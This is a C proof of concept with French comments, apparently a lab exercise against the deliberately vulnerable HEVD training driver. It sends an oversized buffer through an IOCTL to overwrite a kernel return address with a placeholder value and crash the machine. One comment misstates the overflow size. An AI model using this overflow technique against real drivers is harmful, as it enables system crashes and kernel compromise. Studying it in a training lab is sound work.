// PoC du meme ocjectif mais : avec offset rip et address cible dans Win bdg
#include <windows.h>
#include <stdio.h>
#include <string.h>


#define IOCTL_HEVD_BUFFER_OVERFLOW_STACK 0x222003 // IOCTL concerne 

int main(void)
{
    HANDLE hDevice;           // handle vers le device HEVD
    
    DWORD  err = 0;   // code d'erreur des API Windows
          
    DWORD  bytesReturned = 0;   // octets retournés par le driver (non utilisé ici)    

    BOOL ok;  // bolleen (ducoup false or true) qui sont evidement signe pour windows 

        // 1. On prépare le buffer (0x820 octets)
    char buffer[2080];  // 0x820 = 2080 octets
    
   
   memset(buffer, 'A', 2072); 

   UINT64 adresse_cible = 0xDEADBEEFCAFEBABEULL; // trouver dans    Calcule.patterne.py

   memcpy(buffer + 2072, &adresse_cible, 8);

    // Ouverture du devis 
    hDevice = CreateFileA(
        "\\\\.\\HackSysExtremeVulnerableDriver",   // nom du device (symlink)
        GENERIC_READ | GENERIC_WRITE,              // lecture + écriture
        0,                                          // pas de partage
        NULL,                                       // sécurité par défaut
        OPEN_EXISTING,                              // ouvre un objet existant
        FILE_ATTRIBUTE_NORMAL,                      // attributs normaux
        NULL                                        // pas de template
    );

    if (hDevice == INVALID_HANDLE_VALUE) {
        err = GetLastError();
        printf("CreateFile a échoué: %lu (0x%lX)\n", err, err);
        return 1;   
    }

    printf("HEVD ouvert. Handle = %p\n", (void*)hDevice);
    printf("Envoi de 0x820 octets (0x800 de dépassement)...\n");

    // envoi de  la  requete vers le driver 


    // DeviceIoControl envoie le buffer au driver via l'IOCTL 0x222003.
    // Le driver copie 0x820 octets dans un buffer local de 0x800.
    // Les 0x800 octets excédentaires écrasent l'adresse de retour
    // et c'est la que l'ecran bleu de la machien apparet


    ok = DeviceIoControl(
        hDevice,
        IOCTL_HEVD_BUFFER_OVERFLOW_STACK,   // code IOCTL
        buffer,                              // buffer d'entrée
        (DWORD)sizeof(buffer),               // taille d'entrée = 0x820
        NULL,                                // pas de buffer de sortie
        0,                                   // taille de sortie = 0
        &bytesReturned,                      // octets retournés
        NULL                                 // pas d'overlapped
    );

    if (!ok) {
        err = GetLastError();
        printf("DeviceIoControl a échoué: %lu (0x%lX)\n", err, err);
        CloseHandle(hDevice);
        return 1;
    }

    printf("IOCTL envoyé. Octets retournés = %lu\n", bytesReturned);  // Si on arrive ici, le driver n'a pas crashé (ne devrait pas arriver avec 0x820)

    CloseHandle(hDevice);
    return 0;  //// fermeture du Devis 
}
